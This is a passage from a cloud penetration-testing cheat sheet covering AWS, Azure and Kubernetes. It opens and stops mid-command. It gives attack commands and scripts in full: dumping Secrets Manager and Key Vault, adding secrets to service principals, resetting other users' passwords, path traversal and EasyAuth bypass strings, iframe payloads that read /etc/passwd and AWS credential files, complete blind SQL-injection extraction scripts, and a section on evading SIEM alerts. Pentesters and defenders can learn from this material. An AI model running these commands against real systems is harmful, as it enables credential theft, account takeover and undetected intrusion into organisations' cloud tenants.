  --authentication-code2 <code2> \
  --profile <profile>

# Get MFA-authenticated session token
aws sts get-session-token \
  --serial-number arn:aws:iam::<account>:mfa/<name> \
  --token-code <code> \
  --profile <profile>

export AWS_ACCESS_KEY_ID=<key>
export AWS_SECRET_ACCESS_KEY=<secret>
export AWS_SESSION_TOKEN=<token>

# Now assume the MFA-protected role
aws sts assume-role --role-arn <arn> --role-session-name pentest
```

---

## Secrets Manager

First thing to dump after getting elevated creds. DB passwords, API keys, tokens — all here. Try multiple regions.

```bash
aws secretsmanager list-secrets --region us-east-1 --profile <profile>
aws secretsmanager get-secret-value --secret-id <name-or-arn> --region <region> --profile <profile>
```
> `list-secrets` is just metadata — always follow with `get-secret-value` to get the actual value.

---

## STS — Temporary Credentials

```bash
# Assume role
aws sts assume-role \
  --role-arn arn:aws:iam::<account>:role/<role> \
  --role-session-name pentest \
  --profile <profile>

# Verify identity after assuming
aws sts get-caller-identity
```
> Always re-run `get-caller-identity` after assuming to confirm the switch worked.

---

## DynamoDB

NoSQL key-value database. Check if app reads from DynamoDB and passes data into system commands or renderers without sanitization.

```bash
# List tables
aws dynamodb list-tables --region us-east-1 --profile <profile>

# Dump all records from table
aws dynamodb scan --table-name <table> --region us-east-1 --profile <profile>

# Create table
aws dynamodb create-table \
  --table-name <table> \
  --attribute-definitions AttributeName=<key>,AttributeType=S \
  --key-schema AttributeName=<key>,KeyType=HASH \
  --provisioned-throughput ReadCapacityUnits=10,WriteCapacityUnits=10 \
  --region us-east-1 --profile <profile>

# Write item — inject malicious payload
aws dynamodb put-item \
  --table-name <table> \
  --item '{"<key>":{"S":"<value>"},"data":{"S":"<payload>"}}' \
  --region us-east-1 --profile <profile>
```

> If a service reads `data` from DynamoDB and passes it to a PDF renderer (wkhtmltopdf, pd4ml) — inject `<iframe src="file:///etc/passwd">` or `<iframe src="file:///root/.aws/credentials">`.

---

## IAM Role Chaining

When a role has `sts:AssumeRole` on another role — chain assumptions to escalate privileges.

### Detect
```bash
aws iam list-attached-role-policies --role-name <role> --profile <profile>
aws iam get-policy-version --policy-arn <arn> --version-id <v> --profile <profile>
# Look for: "Action": "sts:AssumeRole", "Resource": "arn:aws:iam::<account>:role/<target>"
```

### Assume the next role
```bash
aws sts assume-role \
  --role-arn <target-role-arn> \
  --role-session-name pentest \
  --profile <current-profile>

export AWS_ACCESS_KEY_ID=<key>
export AWS_SECRET_ACCESS_KEY=<secret>
export AWS_SESSION_TOKEN=<token>
aws sts get-caller-identity
```

> Pattern: RoleA (IRSA) → `sts:AssumeRole` → RoleB (elevated) → DynamoDB/S3/Secrets Manager

---

# Azure

## AWS → Azure Mapping

| AWS | Azure |
|-----|-------|
| IAM Users / Roles | Azure AD (Entra ID) Users / Service Principals |
| IAM Policies | RBAC Role Assignments |
| EC2 | Virtual Machine / App Service |
| S3 | Blob Storage |
| Secrets Manager | Key Vault |
| SSM Parameter Store | App Configuration / Key Vault |
| VPC | VNet + NSG |
| Instance Metadata (169.254.169.254) | Instance Metadata (169.254.169.254) — same IP, different API |
| STS AssumeRole | Managed Identity token request |
| CloudTrail | Azure Monitor / Activity Log |
| IAM Role on EC2 | Managed Identity on VM/App Service |
| Lambda | Azure Function App |
| Organizations | Management Groups |

---

## CLI vs PowerShell — Quick Reference

CLI and PowerShell don't always give the same results. PowerShell often shows more details or gives access to things CLI just doesn't expose.

| What                 | CLI (bash)                             | PowerShell                                     |
| -------------------- | -------------------------------------- | ---------------------------------------------- |
| Login                | `az login`                             | `Connect-AzAccount`                            |
| List resources       | `az resource list`                     | `Get-AzResource`                               |
| Role assignments     | `az role assignment list`              | `Get-AzRoleAssignment`                         |
| List users           | `az ad user list`                      | `Get-AzADUser`                                 |
| List groups          | `az ad group list`                     | `Get-AzADGroup`                                |
| Group members        | `az ad group member list --group <id>` | `Get-AzADGroupMember -GroupObjectId <id>`      |
| Add to group         | no native way                          | `Add-AzADGroupMember`                          |
| List SPs             | `az ad sp list --all`                  | `Get-AzADServicePrincipal`                     |
| List App Regs        | `az ad app list --all`                 | `Get-AzADApplication`                          |
| App owners           | painful                                | `Get-AzADApplicationOwner -ApplicationId <id>` |
| Add secret to SP     | `az ad app credential reset`           | `New-AzADAppCredential`                        |
| Key Vault secrets    | `az keyvault secret list`              | `Get-AzKeyVaultSecret`                         |
| Storage containers   | `az storage container list`            | `Get-AzStorageContainer`                       |
| Automation runbooks  | `az automation runbook list`           | `Get-AzAutomationRunbook`                      |
| Automation variables | limited                                | `Get-AzAutomationVariable`                     |
| VM run command       | `az vm run-command invoke`             | `Invoke-AzVMRunCommand`                        |

> **Rule:** if CLI gives `Forbidden` or returns nothing useful — switch to PowerShell. Especially for group membership, App Registration owners, and Automation Account stuff.

---

## Credentials & Setup

### Login
```bash
az login                          # browser-based
az login --use-device-code        # device code flow (headless)
az login -u <user> -p '<pass>'    # username/password (ROPC)
az login -u <user> -p '<pass>' --allow-no-subscriptions  # for accounts with no subscription
```

```powershell
Connect-AzAccount                              # browser-based
Connect-AzAccount -UseDeviceAuthentication     # device code
Connect-AzAccount -Credential (Get-Credential) # username/password
```

> If the password has `!!` in it — bash history expansion will break it. Use `set +H` before the command or wrap in single quotes.

### Get Graph API token via ROPC (when az cli session won't switch accounts)
```bash
set +H
curl -s -X POST "https://login.microsoftonline.com/<tenantId>/oauth2/v2.0/token" \
  -d "grant_type=password&client_id=1950a258-227b-4e31-a9cf-717495945fc2&username=<user>&password=<pass>&scope=https://graph.microsoft.com/.default"

# Extract token directly
TOKEN=$(curl -s -X POST "https://login.microsoftonline.com/<tenantId>/oauth2/v2.0/token" \
  -d "grant_type=password&client_id=1950a258-227b-4e31-a9cf-717495945fc2&username=<user>&password=<pass>&scope=https://graph.microsoft.com/.default" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")
```
> `client_id=1950a258-227b-4e31-a9cf-717495945fc2` — public Microsoft Azure PowerShell app ID. Use it for ROPC without registering your own app.

### Check token scopes (what the account can do)
```bash
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep -E "scp|roles|wids"
```
- `scp` — delegated permissions
- `wids` — directory role IDs (Global Admin = 62e90394-69f5-4237-9190-012177145e10)
- `roles` — application permissions

### Configure & switch accounts
```bash
az account list --all
az account set --subscription <id>
az account show
```

```powershell
Get-AzContext
Set-AzContext -Subscription <id>
Get-AzSubscription
```

### Credential precedence
1. Environment variables (`AZURE_CLIENT_ID`, `AZURE_CLIENT_SECRET`, `AZURE_TENANT_ID`)
2. `az login` / `Connect-AzAccount` session (`~/.azure/`)
3. Managed Identity (inside Azure VM/App Service)

---

## Enumeration

```bash
az account show
az ad signed-in-user show
az account list --all
az resource list --output table
```

```powershell
Get-AzContext
Get-AzResource | Format-Table Name, ResourceType, ResourceGroupName
Get-AzRoleAssignment  # all assignments for current user + inherited through groups
```

---

## SIEM Evasion — Low-Noise Enumeration

### Low-noise (safe to run freely)
```
az webapp show / identity show / auth show
az role assignment list
az resource list
az ad user list / group list
az keyvault list
az storage account list
GET requests to Graph API
GET requests to management.azure.com
```

### High-noise (triggers SIEM — use carefully)
```
az webapp config appsettings list   ← secrets access, often alerted
az webapp config appsettings set    ← config change
az webapp restart                   ← service disruption
az role assignment create/delete    ← privilege change
az keyvault secret set/delete       ← secret modification
Any POST/PATCH/DELETE to Graph API  ← write operations
Password resets                     ← always alerted
New service principal creation      ← always alerted
```

> Rule: GET = read = low noise. POST/PATCH/PUT/DELETE = write = high noise.

---

## Azure AD (Entra ID)

### Users
```bash
az ad user list --output table
az ad user show --id <upn-or-objectid>
```

```powershell
Get-AzADUser | Select-Object DisplayName, UserPrincipalName, Id | Format-Table
Get-AzADUser -UserPrincipalName <upn>

# dump all users to file
Get-AzADUser | Select-Object DisplayName, UserPrincipalName | Export-Csv /tmp/users.csv
```

### Groups
```bash
az ad group list --output table
az ad group member list --group <name-or-id>
az ad group show --group <name-or-id>
```

```powershell
Get-AzADGroup | Format-Table DisplayName, Id, Description
Get-AzADGroupMember -GroupObjectId <id>

# add yourself to group (if you're owner)
Add-AzADGroupMember -TargetGroupObjectId <group-id> -MemberObjectId <your-id>
```

### Service Principals
```bash
az ad sp list --all --output table
az ad sp show --id <appId-or-objectid>
```

```powershell
Get-AzADServicePrincipal | Format-Table DisplayName, AppId, Id
Get-AzADServicePrincipal -DisplayName <name>
```

### App Registrations
```bash
az ad app list --all --output table
az ad app show --id <appId>
```

```powershell
Get-AzADApplication | Format-Table DisplayName, AppId, Id

# find apps where you're owner
Get-AzADApplication | ForEach-Object {
    $owners = Get-AzADApplicationOwner -ApplicationId $_.Id
    if ($owners.UserPrincipalName -contains "<your-upn>") {
        $_ | Select-Object DisplayName, AppId, Id
    }
}

# owners of a specific app
Get-AzADApplicationOwner -ApplicationId <app-id>
```

### ROADrecon

Best tool for a full Entra ID dump into a local DB with a web UI you can actually navigate.

```bash
# auth via existing az cli token (preferred — avoids Microsoft blocking the request)
AADGraph=$(az account get-access-token --resource https://graph.windows.net/ --query accessToken --output tsv)
roadrecon auth --access-token $AADGraph

# or directly with username/password (Microsoft sometimes blocks this)
roadrecon auth -u <user> -p <pass>

# collect everything
roadrecon gather

# start web UI → http://127.0.0.1:5000
roadrecon gui

# export to BloodHound
roadrecon plugin bloodhound --neodatabase localhost -du neo4j -dp password
```

> Collects: users, groups, applications, service principals, role assignments, conditional access policies, devices.
> In the web UI: Users → your user → "Owned objects" tab — shows everything you control.

---

## RBAC

Controls what Azure resources an identity can access. Roles are assigned at scope: Management Group > Subscription > Resource Group > Resource.

### Key built-in roles
| Role | Access |
|------|--------|
| Owner | Full access + manage permissions |
| Contributor | Full access, cannot manage permissions |
| Reader | Read-only |
| User Access Administrator | Manage permissions only |
| Key Vault Secrets User | Read secret values |
| Key Vault Reader | Read metadata, not values |
| Storage Blob Data Reader | Read blobs |
| Storage Blob Data Contributor | Read/write/delete blobs |
| Website Contributor | Manage App Service (includes Kudu access) |

### Enumeration
```bash
az role assignment list --assignee <upn-or-objectid> --output table
az role assignment list --all --output table
az role definition list --output table

# check what a custom role actually allows
az role definition list --query "[?roleName=='<custom role name>']" -o json
```

```powershell
Get-AzRoleAssignment  # current user + inherited through groups
Get-AzRoleAssignment -ObjectId <objectid>
Get-AzRoleAssignment -Scope /subscriptions/<subId>/resourceGroups/<rg>
```

---

## Service Principal Abuse

The main lateral movement path in Azure. If you own the App Registration or have AZAppAdmin — just add your own secret and login as the SP. The SP usually has way more permissions than the user you started with.

```
Your user → AZOwner/AZAppAdmin → App Registration → Add credential → Login as SP → SP permissions
```

### Add Secret to SP (AZOwner/AZAppAdmin)

```bash
# CLI
az ad app credential reset --id <app-id> --append
# --append = keeps existing secrets, just adds yours on top

# or capture output directly
az ad app credential reset --id <app-id> --append \
  | python3 -c "import sys,json; d=json.load(sys.stdin); print(d['appId'], d['password'], d['tenant'])"
```

```powershell
# PowerShell
$cred = New-AzADAppCredential -ApplicationId <app-id> -EndDate (Get-Date).AddYears(1)
$cred.SecretText  # your new secret
```

### Login as Service Principal

```bash
az login --service-principal \
  -u <appId> \
  -p '<secret>' \
  --tenant <tenantId>

az account show  # verify
az resource list --output table  # see what the SP can access
```

```powershell
$sp = New-Object PSCredential("<appId>", (ConvertTo-SecureString "<secret>" -AsPlainText -Force))
Connect-AzAccount -ServicePrincipal -Credential $sp -Tenant <tenantId>

Get-AzContext
Get-AzResource
Get-AzRoleAssignment
```

> After logging in as SP — run `Get-AzRoleAssignment` and `Get-AzResource` to see what it has access to.

---

## Authentication Administrator Abuse

Can reset passwords and MFA for non-privileged users. Great for taking over regular accounts that might have interesting resource access.

```
Your user → Authentication Administrator role → reset password of target user → login as them
```

```powershell
# find non-admin users (potential targets)
Get-AzADUser | Where-Object { $_.UserPrincipalName -notlike "*admin*" }

# reset password via Graph API
$body = @{ passwordProfile = @{ password = "NewP@ss2024!"; forceChangePasswordNextSignIn = $false } } | ConvertTo-Json
$headers = @{ Authorization = "Bearer $TOKEN"; "Content-Type" = "application/json" }
Invoke-RestMethod -Uri "https://graph.microsoft.com/v1.0/users/<objectId>" -Method PATCH -Headers $headers -Body $body

# or via az cli
az ad user update --id <upn> --password "NewP@ss2024!" --force-change-password-next-sign-in false
```

> **Limitation:** Authentication Administrator can't reset passwords for Global Admin, Privileged Role Admin, or another Authentication Administrator.

---

## Azure Blob Storage

Equivalent to S3. Containers have three access levels:
- **Private** — requires authentication and explicit role (Storage Blob Data Reader minimum)
- **Blob** — anonymous read access to individual blobs (no container listing)
- **Container** — full anonymous read including container listing

### Attack vectors
1. **Anonymous public container** — no auth required
2. **Credentials in blobs** — config files, XML, JSON with hardcoded secrets
3. **Overprivileged user** — Storage Blob Data Reader can download everything
4. **SAS token leak** — Shared Access Signature in URL gives time-limited access without login
5. **Storage Account Key** — full access, bypasses RBAC completely

### Enumeration flow
```bash
# Find storage accounts
az storage account list --output table

# Anonymous access check (no auth)
curl "https://<account>.blob.core.windows.net/<container>?restype=container&comp=list"

# List containers (authenticated via RBAC)
az storage container list --account-name <account> --auth-mode login --output table

# List blobs
az storage blob list --account-name <account> --container-name <container> --auth-mode login --output table

# Download
az storage blob download --account-name <account> --container-name <container> \
  --name <file> --auth-mode login --file /tmp/<file>
```

```powershell
$sa = Get-AzStorageAccount -ResourceGroupName <rg> -Name <account>
$ctx = $sa.Context
Get-AzStorageContainer -Context $ctx
Get-AzStorageBlob -Container <container> -Context $ctx
Get-AzStorageBlobContent -Container <container> -Blob <file> -Destination /tmp/ -Context $ctx
```

### Storage Account Key-based access

If `az storage container list --auth-mode login` → Forbidden — try with a key instead.

```bash
# get keys (requires listKeys action)
az storage account keys list --account-name <account> --resource-group <rg>

# use key to access
az storage container list --account-name <account> --account-key <key>
az storage blob list --account-name <account> --container-name <container> --account-key <key>
az storage blob download --account-name <account> --container-name <container> \
  --name <file> --account-key <key> --file /tmp/<file>
```

```powershell
$keys = Get-AzStorageAccountKey -ResourceGroupName <rg> -Name <account>
$ctx = New-AzStorageContext -StorageAccountName <account> -StorageAccountKey $keys[0].Value
Get-AzStorageContainer -Context $ctx
Get-AzStorageBlob -Container <container> -Context $ctx
```

> Storage Account Key = root access to everything in that storage account. RBAC doesn't matter at all.

### Black-box container enumeration (no credentials)
```bash
# Brute-force common container names — 200=public, 403=private exists, 404=not exist
for c in backup backups data files config configs dev staging prod logs scripts ssh keys secrets documents images uploads private internal archive; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "https://<account>.blob.core.windows.net/$c?restype=container&comp=list")
  echo "$c → $code"
done
```

---

## Key Vault

SSH keys, DB passwords, certificates — everything that shouldn't be in code ends up here. Equivalent to AWS Secrets Manager + KMS combined.

```bash
az keyvault list --output table
az keyvault secret list --vault-name <vault> --output table
az keyvault secret show --vault-name <vault> --name <secret-name>
az keyvault secret download --vault-name <vault> --name <secret-name> --file /tmp/secret.txt
az keyvault key list --vault-name <vault> --output table
az keyvault certificate list --vault-name <vault> --output table
```

```powershell
Get-AzKeyVault
Get-AzKeyVaultSecret -VaultName <vault>
Get-AzKeyVaultSecret -VaultName <vault> -Name <secret> -AsPlainText
```

> Need `Key Vault Secrets User` role (RBAC) or legacy access policy.
> `ForbiddenByFirewall` = vault has network restrictions. Need to be inside Azure — use a VM, App Service, or Automation runbook running on a Hybrid Worker.

---

## App Service

PaaS web hosting. The Kudu/SCM endpoint is gold — it gives you a shell inside Azure, which means you bypass SQL firewall rules and can hit internal services. Always check for Managed Identity too.

### Enumeration
```bash
az webapp list --output table
az webapp config show --name <app> --resource-group <rg>
az webapp config appsettings list --name <app> --resource-group <rg>
az webapp config connection-string list --name <app> --resource-group <rg>
az webapp identity show --name <app> --resource-group <rg>
```

```powershell
Get-AzWebApp | Format-Table Name, ResourceGroup, DefaultHostName
Get-AzWebApp -Name <app> -ResourceGroupName <rg>
```

### Path Traversal & File Inclusion

Azure App Service runs on IIS (Windows). Path traversal uses backslash `\` not forward slash `/`.

```bash
# EasyAuth bypass
/status/../          → 200 (traversal bypasses auth check)

# File inclusion via query parameter
?status=..\web.config
?status=..\..\appsettings.json
?status=..\admin\login.aspx.cs
?status=..%5cweb.config

# Depth enumeration
?status=..\appsettings.json
?status=..\..\appsettings.json
?status=..\..\..\appsettings.json
```

**High-value target files:**
```
web.config              → connection strings, API keys, auth config
appsettings.json        → .NET Core config, secrets
appsettings.Production.json
connectionstrings.config
*.aspx.cs               → C# source code, hardcoded credentials
Global.asax.cs          → application-level config
```

> 500 error on traversal = file found but executed → switch to non-executable: `.json`, `.config`, `.cs`, `.txt`

### Kudu SCM endpoint

Built-in management console at `https://<app>.scm.azurewebsites.net`

> Website Contributor → Kudu access → shell inside Azure → SQL firewall bypass

```bash
# File system browser
https://<app>.scm.azurewebsites.net/api/vfs/

# Process list
https://<app>.scm.azurewebsites.net/api/processes/

# Debug console (RCE if accessible)
https://<app>.scm.azurewebsites.net/DebugConsole

# All environment variables
https://<app>.scm.azurewebsites.net/Env
```

```powershell
# From Kudu — connect to Azure SQL (App Service IP whitelisted in SQL firewall)
sqlcmd -S <server>.database.windows.net -d <db> -U <user> -P '<pass>' -Q "SELECT name FROM sys.tables"
```

### Deployment Credentials

```bash
# Get deployment credentials (username/password for FTP/Kudu)
az webapp deployment list-publishing-credentials --name <app> --resource-group <rg>
# Returns publishingUserName and publishingPassword — use for basic auth on Kudu
```

---

## Managed Identity + IMDS

Managed Identity = AWS EC2 Instance Profile. App Service/VM gets an identity without storing any credentials anywhere.

### How to detect Managed Identity
```bash
az webapp identity show --name <app> --resource-group <rg>
# Presence of IDENTITY_ENDPOINT and IDENTITY_HEADER in Kudu Env = Managed Identity assigned
```

### App Service (Kudu) — IDENTITY_ENDPOINT approach

```powershell
# From Kudu Debug Console → PowerShell
$resource = "https://management.azure.com/"
$url = "$($env:IDENTITY_ENDPOINT)?api-version=2019-08-01&resource=$resource"
$response = Invoke-RestMethod -Method Get -Uri $url -Headers @{ 'X-Identity-Header' = $env:IDENTITY_HEADER }
$response.access_token
```

```bash
# From Kudu bash console
curl -s "$IDENTITY_ENDPOINT?api-version=2019-08-01&resource=https://management.azure.com/" \
  -H "X-Identity-Header: $IDENTITY_HEADER"
```

### VM / General Azure resource — IMDS approach
```bash
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# Graph API token
curl -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://graph.microsoft.com/"
```

### Use token to call Azure APIs
```bash
TOKEN="<access_token>"

# Enumerate accessible resources
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/<subId>/resources?api-version=2021-04-01" \
  | python3 -m json.tool

# List Key Vault secrets
curl -H "Authorization: Bearer $TOKEN" \
  "https://<vault>.vault.azure.net/secrets?api-version=7.4"

# Check token claims
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep -E "wids|oid|xms_mirid|appid"
```

---

## Automation Account

Automation runs PowerShell/Python on a schedule. The interesting stuff: runbooks (read the source for creds), credentials (names visible, values not — but you can abuse the runbook to print them), variables (unencrypted ones are readable directly with Reader access), and the RunAs Service Principal (usually has Contributor somewhere).

### Automation Account Enumeration

```bash
az automation account list --output table
az automation runbook list --automation-account-name <account> --resource-group <rg> --output table
az automation credential list --automation-account-name <account> --resource-group <rg>
az automation variable list --automation-account-name <account> --resource-group <rg>
```

```powershell
Get-AzAutomationAccount
Get-AzAutomationAccount -ResourceGroupName <rg> -Name <account>

# Runbooks
Get-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account>

# export runbook — read the source code for hardcoded creds
Export-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> -Name <runbook> -Output .

# credentials — names only, passwords not readable via API
Get-AzAutomationCredential -ResourceGroupName <rg> -AutomationAccountName <account> | Format-Table Name, CreationTime

# Variables — CRITICAL: unencrypted values are readable with Reader!
Get-AzAutomationVariable -ResourceGroupName <rg> -AutomationAccountName <account> | fl Name, Value, Description

# Certificates
Get-AzAutomationCertificate -ResourceGroupName <rg> -AutomationAccountName <account>
```

### Runbook Abuse (PrivEsc)

If you have **Contributor** or higher on the Automation Account — modify the runbook to execute code as the RunAs Service Principal.

```powershell
# read credentials from runbook (if you have Contributor)
# append to existing runbook:
$cred = Get-AutomationPSCredential -Name <credential-name>
$cred.GetNetworkCredential().UserName
$cred.GetNetworkCredential().Password

# or run commands as the RunAs SP
$Conn = Get-AutomationConnection -Name AzureRunAsConnection
Connect-AzAccount -ServicePrincipal -TenantId $Conn.TenantId -ApplicationId $Conn.ApplicationId -CertificateThumbprint $Conn.CertificateThumbprint
# SP has its own permissions — check what it can do
Get-AzRoleAssignment
Get-AzResource
```

```powershell
# update runbook content
$content = Get-Content ./Schedule-VMStartStop.ps1 -Raw
$content += "`n`$cred = Get-AutomationPSCredential -Name 'automate-default'`n`$cred.GetNetworkCredential().Password"
Set-Content ./Schedule-VMStartStop.ps1 $content

Import-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> \
  -Name <runbook> -Path ./Schedule-VMStartStop.ps1 -Type PowerShell -Force

Publish-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> -Name <runbook>

Start-AzAutomationRunbook -ResourceGroupName <rg> -AutomationAccountName <account> \
  -Name <runbook> -Parameters @{Action="Start"}
```

### Automation Variables

Automation Variables come in two types:
- **Encrypted** — value not readable via API even with Reader, only accessible inside a runbook
- **Unencrypted** — anyone with Reader can read the value directly via `Get-AzAutomationVariable`

```powershell
# read all variables — if any unencrypted ones have secrets in them — JACKPOT
Get-AzAutomationVariable -ResourceGroupName <rg> -AutomationAccountName <account> | fl Name, Value, Description, Encrypted
```

---

## VM Run Command

Contributor on a VM = you can run commands on it without SSH or RDP. Doesn't matter if the firewall blocks port 22 — this goes through the Azure agent.

```bash
az vm run-command invoke \
  --resource-group <rg> \
  --name <vm-name> \
  --command-id RunShellScript \
  --scripts "id && whoami && cat /etc/passwd"

# Windows VM
az vm run-command invoke \
  --resource-group <rg> \
  --name <vm-name> \
  --command-id RunPowerShellScript \
  --scripts "whoami; Get-LocalUser; cat C:\Users\<user>\.azure\accessTokens.json"
```

```powershell
Invoke-AzVMRunCommand -ResourceGroupName <rg> -VMName <vm-name> \
  -CommandId RunShellScript -ScriptString "id && cat /home/*/.bash_history"

# Windows
Invoke-AzVMRunCommand -ResourceGroupName <rg> -VMName <vm-name> \
  -CommandId RunPowerShellScript -ScriptString "whoami; net user; Get-ChildItem C:\Users"
```

> No SSH or RDP needed — bypasses firewall/NSG completely. Does get logged in Azure Activity Log though.

---

## Azure AD Roles — What's Dangerous, What's Not

### High-Priority (Dangerous) Roles

| Role | Why It's Dangerous |
|------|-------------------|
| Global Administrator | Full control over the entire tenant |
| Privileged Role Administrator | Can assign any role including Global Admin |
| Privileged Authentication Administrator | Can reset password and MFA for ANY user including admins |
| Authentication Administrator | Can reset password and MFA for non-privileged users |
| Application Administrator | Can add credentials to any App Registration |
| Cloud Application Administrator | Same as App Administrator, no Application Proxy |
| User Access Administrator | Can assign RBAC roles on Azure resources |
| Owner (RBAC) | Full control over a resource including permission management |
| Contributor (RBAC) | Full control over a resource |

### Low-Priority (Less Interesting) Roles

| Role | Why It's Not Interesting |
|------|-------------------------|
| Directory Readers | Reads basic directory info, no sensitive data |
| Printer Technician | Manages printers only |
| Attribute Definition Reader | Reads custom attribute definitions |

> Rule of thumb: any role with "Admin", "Privileged", or "Access" in the name — always dig deeper.

### Attack Path Logic in BloodHound

```
Your user → group → owns App → add secret to App →
login as Service Principal → SP has dangerous role → profit
```

Key edges:
- `AZOwner` — full control over the object
- `AZAppAdmin` — can add credentials to an App Registration
- `AZRunsAs` — App Registration is linked to a Service Principal
- `AZPrivilegedAuthAdmin` — can reset password and MFA
- `AZGlobalAdmin` — full tenant control
- `AZAddOwner` — can add yourself as owner of an object
- `AZAddMember` — can add yourself to a group
- `AZOwns` → group → `AZHasRole` → Key Vault / Storage / etc.

---

## BloodHound (Azure AD)

```bash
# AzureHound — collect Azure AD data
./azurehound -u <user> -p <pass> list --tenant <tenantId> -o output.json

# With token
./azurehound -j "<token>" list -o output.json
```

**BloodHound methodology:**
1. Start from your own user → inspect all outbound edges
2. Check groups you're a member of — what can those groups do
3. Pre-built queries: `Shortest Path to Global Admin`, `Principals with Privileged Roles`
4. App Registrations and Service Principals — usually have way more permissions than they should
5. Build the attack chain from your user toward the highest privileges

---

## Azure Table Storage

NoSQL key-value storage. Often used for structured data — customer lists, logs, config records.

```bash
az storage table list --account-name <account> --auth-mode login --output table
az storage entity query --account-name <account> --table-name <table> --auth-mode login
az storage entity query --account-name <account> --table-name <table> \
  --filter "PartitionKey eq '<value>'" --auth-mode login
```

```powershell
$ctx = (Get-AzStorageAccount -ResourceGroupName <rg> -Name <account>).Context
Get-AzStorageTable -Context $ctx
# reading entities needs Microsoft.Azure.Cosmos.Table or REST API
```

> Custom roles with `tableServices/tables/entities/read` are easy to miss — always check the role definition with `az role definition list` when you see a non-standard role name.

---

## Azure Function App

Serverless compute — code runs on HTTP trigger. Equivalent to AWS Lambda.

### Enumeration via management API
```bash
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/<sub>/resourceGroups/<rg>/providers/Microsoft.Web/sites/<fn>/functions?api-version=2019-08-01" \
  | python3 -m json.tool
```

### SQL Injection — testing methodology

```bash
# Confirm the endpoint
curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "test@example.com"}'

# Test for error-based SQLi
curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "'"'"'"}'

# Time-based SQLi confirmation
# MSSQL
time curl -s https://<fn>.azurewebsites.net/api/<trigger> \
  -d '{"email": "'"'"' WAITFOR DELAY '"'"'0:0:05'"'"'--"}'

# MySQL
time curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "'"'"' sleep(5)--"}'

# PostgreSQL
time curl -s https://<fn>.azurewebsites.net/api/<trigger> -d '{"email": "'"'"'; SELECT pg_sleep(5)--"}'
```

### Time-based blind SQLi — data exfiltration (MSSQL)

```bash
#!/bin/bash
URL="https://<fn>.azurewebsites.net/api/<trigger>"
curl -s -X POST "$URL" --data '{"email": "warmup"}' > /dev/null

# Find table name length
for ((i = 1; i <= 50; i++)); do
    SECONDS=0
    curl -s -X POST "$URL" --data @<(cat <<EOF
{"email": "' IF (SELECT LEN((SELECT TOP 1 NAME FROM sysobjects WHERE xtype='U')))=$i WAITFOR DELAY '0:0:08'--"}
EOF
) > /dev/null
    if [ $SECONDS -gt 7 ]; then
        echo "Table name length: $i"
        break
    fi
done
```

```bash
#!/bin/bash
URL="https://<fn>.azurewebsites.net/api/<trigger>"
TABLE_LEN=<n>
curl -s -X POST "$URL" --data '{"email": "warmup"}' > /dev/null

found_chars=""
for ((i = 1; i <= TABLE_LEN; i++)); do
    for j in $(seq 97 122) $(seq 48 57) 95; do
        SECONDS=0
        curl -s -X POST "$URL" --data @<(cat <<EOF
{"email": "'IF ASCII(LOWER(SUBSTRING((SELECT TOP 1 NAME FROM sysobjects WHERE xtype='U'),$i,1)))=$j WAITFOR DELAY '00:00:08'--"}
EOF
) > /dev/null
        if [ $SECONDS -gt 7 ]; then
            char=$(printf "\\x$(printf '%x' $j)")
            found_chars+="$char"
            echo "Position $i: $char  →  so far: $found_chars"
            break
        fi
    done
done
echo "Table Name: $found_chars"
```

> WAITFOR delay 8s + threshold 7s — absorbs network jitter. First warmup request prevents TCP setup latency false positives.

---

# Kubernetes / EKS

## Setup — Variables Inside a Pod

```bash
export TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
export CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
export APISERVER=https://kubernetes.default.svc
export NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
```

> These files are automatically mounted in every pod.

### Who am I?
```bash
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep sub
```

---

## Kubernetes — Enumeration

### List namespaces
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces | python3 -m json.tool | grep '"name"'
```

### List pods
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/<namespace>/pods | python3 -m json.tool
```

### List secrets
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/<namespace>/secrets | python3 -m json.tool
```

### Read a specific secret
```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/<namespace>/secrets/<secret-name> \
  | python3 -m json.tool
# Values are base64 encoded — decode: echo "<value>" | base64 -d
```

---

## Kubernetes — RBAC Enumeration

### What can I do in a namespace?
```bash
curl -s --cacert $CACERT \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -X POST $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$NS\"}}" \
  | python3 -m json.tool
```

### Check permissions across all namespaces
```bash
for ns in default kube-system monitoring staging production; do
  echo "=== $ns ==="
  curl -s --cacert $CACERT \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -X POST $APISERVER/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
